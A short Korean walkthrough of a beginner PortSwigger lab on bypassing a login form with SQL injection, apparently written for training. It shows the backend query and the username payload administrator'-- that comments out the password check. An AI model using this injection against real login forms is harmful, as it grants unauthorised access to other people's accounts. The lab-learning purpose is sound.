# SQL 인젝션으로 로그인 우회

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/lab-login-bypass)
- 주제: SQL injection · 난이도: 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

`administrator` 계정의 비밀번호를 몰라도 로그인한다.

## 정찰

로그인 쿼리는 대략 이렇다.

```sql
SELECT * FROM users WHERE username = 'wiener' AND password = 'peter'
```

## 풀이

username 필드에 주석을 넣어 비밀번호 조건을 지운다.

```
username: administrator'--
password: (아무거나)
```

쿼리가 이렇게 바뀐다.

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'
```

`--` 뒤가 주석이 되어 비밀번호 검사가 사라지고, administrator로 로그인된다.

## 포인트

- 비밀번호 쪽이 아니라 **username 쪽**에 인젝션해야 비밀번호 조건을 주석으로 지울 수 있다.
